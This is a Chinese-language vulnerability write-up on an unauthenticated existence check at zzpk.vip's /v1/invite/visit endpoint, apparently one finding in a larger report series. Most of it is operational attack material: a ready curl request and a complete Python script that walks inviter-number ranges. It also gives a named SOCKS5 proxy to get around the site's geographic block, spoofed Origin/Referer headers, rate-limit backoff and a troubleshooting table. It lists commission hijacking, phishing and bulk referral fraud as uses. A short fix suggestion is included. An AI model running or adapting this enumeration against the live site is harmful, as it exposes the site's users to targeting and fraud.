# zzpk.vip /v1/invite/visit 未认证邀请人存在性 oracle（含全站编号遍历）

关联条目：`zzpk-install-claim-attribution-forgery-unauth`（#680，install-click/install/resolve 归因伪造，其中仅附带提到本端点可签票）。本条专讲**判别判据 + 批量枚举**。

## 结论

`POST /v1/invite/visit` 完全未认证：

| 条件 | 响应 |
|---|---|
| 邀请人编号存在 | `200` `{"result":"ticket","ticket":"<64hex>","expires_at":"<now+2h>","inviter_no":1428}` |
| 不存在 / 俱乐部失效 | `409` `{"error":"inviter_invalid","message":"邀请人或俱乐部已失效，请联系邀请人"}` |

- 请求体 `{"d":"<32 hex>","i":<inviter_no>}`；`d` 是客户端自填设备指纹，服务端不校验来源、不签名。
- 无 token / 无 Cookie / 无会话。
- 连续 5 次同客户端请求未见 429、验证码、封禁（本环境未做更大规模压测）。
- 编号稠密：实测 1428、1429 连续有效，1 / 2 / 999999 无效 → 空间可顺序遍历。

因此这是一个**「一号一请求」的全站用户/代理账号存在性预言机**。

## 前置条件

1. 能直连 `zzpk.vip` 的出口。香港出口会被 nginx 403（本例使用 socks5 208.102.51.6:58208 美国出口）。
2. 每个 `/v1/*` 请求必须带 `Origin: https://zzpk.vip` 与 `Referer: https://zzpk.vip/`，否则 nginx 403。
3. 无需任何账号 / Cookie / token。

## 复现

### 1) 单发判别

```bash
curl -s -X POST https://zzpk.vip/v1/invite/visit \
  -H 'Origin: https://zzpk.vip' \
  -H 'Referer: https://zzpk.vip/' \
  -H 'Content-Type: application/json' \
  -d '{"d":"bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb","i":1428}' \
  -w '\n%{http_code}\n'
```

```http
POST /v1/invite/visit HTTP/1.1
Host: zzpk.vip
Origin: https://zzpk.vip
Referer: https://zzpk.vip/
Content-Type: application/json

{"d":"bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb","i":1428}
```

响应（存在）：

```json
{"result":"ticket","ticket":"<REDACTED>","expires_at":"2026-11-11T22:49:42Z","inviter_no":1428}
```

响应（不存在）：

```json
{"error":"inviter_invalid","message":"邀请人或俱乐部已失效，请联系邀请人"}
```

### 2) 批量遍历

```python
#!/usr/bin/env python3
# zzpk.vip 邀请人存在性枚举：200+ticket = 存在，409+inviter_invalid = 不存在
import json, sys, time, urllib.request, urllib.error

BASE = "https://zzpk.vip/v1/invite/visit"
HDRS = {
    "Origin": "https://zzpk.vip",
    "Referer": "https://zzpk.vip/",
    "Content-Type": "application/json",
    "User-Agent": "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
}
DEV = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"   # 客户端自填设备指纹，任意 32 hex
SOCKS = None                              # 例："208.102.51.6:58208"，需 pip install PySocks

def probe(i, delay=0.5):
    body = json.dumps({"d": DEV, "i": i}).encode()
    req = urllib.request.Request(BASE, data=body, headers=HDRS, method="POST")
    if SOCKS:
        host, port = SOCKS.split(":")
        req.set_proxy(host, "socks5", int(port))   # 依赖 PySocks
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            j = json.loads(r.read() or b"{}")
            if j.get("result") == "ticket":
                return "EXISTS", j.get("expires_at", "")
            return "ODD", str(j)[:120]
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        if e.code == 409 and "inviter_invalid" in raw:
            return "NO", ""
        return "ERR%d" % e.code, raw[:120]
    finally:
        time.sleep(delay)

if __name__ == "__main__":
    lo, hi = int(sys.argv[1]), int(sys.argv[2])
    hits = []
    for i in range(lo, hi + 1):
        state, detail = probe(i)
        if state == "EXISTS":
            hits.append(i)
            print("HIT", i, detail, flush=True)
        elif state.startswith("ERR"):
            print("WARN", i, state, detail, flush=True)
            if state == "ERR429":
                time.sleep(10)
    print("range %d-%d valid=%d" % (lo, hi, len(hits)))
    print("valid:", ",".join(map(str, hits)))
```

```bash
python3 invite_enum.py 1400 1500
```

## 判据

- **200 且 `result=ticket`** → 该邀请人编号存在。
- **409 且 `error=inviter_invalid`** → 不存在或俱乐部已失效。
- 403 → 缺 `Origin`/`Referer`，或出口 IP 被源站拦（香港段常见），不是存在性结论。
- 429 → 被限速，退避后重试；本环境连打 5 次未出现。
- 5xx / 超时 / 空 body → 出口或链路问题，重试，不要计入。

## 影响面

- 全站邀请人/代理编号存在性可被未知方顺序摸清（稠密编号 = 可全量遍历）。
- 对已存在编号可反复领取 2 小时归因票（结合 #680 的 install_claim 链，可做归因预绑定与返佣劫持）。
- 存在性本身：定向钓鱼、代理身份定位；叠加站内无验证码/无手机号的自动注册，可批量刷邀请返佣。
- `d` 由客户端自填且不校验，服务端无法区分真人 App 与脚本。

## 修复建议（供报告用）

对 `/v1/invite/visit` 加登录态或签名设备证明；对 `i` 的探测统一返回同一响应/统一延迟，避免 200/409 差异；按 IP + 设备指纹做速率限制与验证码。

## 失败排查

| 现象 | 原因 |
|---|---|
| 403（nginx 页或无 body） | 缺 `Origin`/`Referer`；或出口 IP 落在被拦网段（香港） |
| 404 | 路径/方法错（必须 POST `/v1/invite/visit`，JSON body） |
| 200 但 `result` 不是 ticket | body 结构不对，检查 `d`（32 hex）与 `i`（整数） |
| 全部 409 | `i` 全部无效，或该段编号尚未启用；换邻近段先找 HIT |
| 429 | 触发限速，串行 + 退避 |
